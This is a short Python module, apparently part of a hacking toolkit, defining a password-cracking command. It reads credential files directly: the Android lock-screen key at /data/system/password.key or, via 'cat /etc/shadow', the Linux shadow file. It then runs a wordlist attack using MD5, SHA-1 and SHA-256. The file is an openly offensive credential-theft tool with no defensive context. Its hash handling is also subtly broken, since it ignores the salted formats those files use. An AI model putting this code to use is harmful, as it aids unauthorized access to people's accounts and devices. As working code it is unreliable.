import hashlib
from utils import can
from platform import PROFILE

def run_crack():
    h = input("hash (empty=sys): ").strip()
    if not h:
        if not can("sysfiles"): print("[!] no sysfiles"); return
        if PROFILE.os == "android":
            h = open("/data/system/password.key","rb").read().hex() if __import__("os").path.exists("/data/system/password.key") else ""
        else:
            from utils import run
            h = run("cat /etc/shadow", silent=True).decode().split(":")[1] if PROFILE.os=="linux_pc" else ""
        if not h: print("[!] no hash"); return
    try:
        for w in open(input("wordlist (wordlist.txt): ").strip() or "wordlist.txt"):
            w = w.strip()
            if hashlib.md5(w.encode()).hexdigest()==h or hashlib.sha1(w.encode()).hexdigest()==h or hashlib.sha256(w.encode()).hexdigest()==h:
                print(f"[+] {w}"); return
    except FileNotFoundError:
        print("[!] no wordlist")
    print("[-]")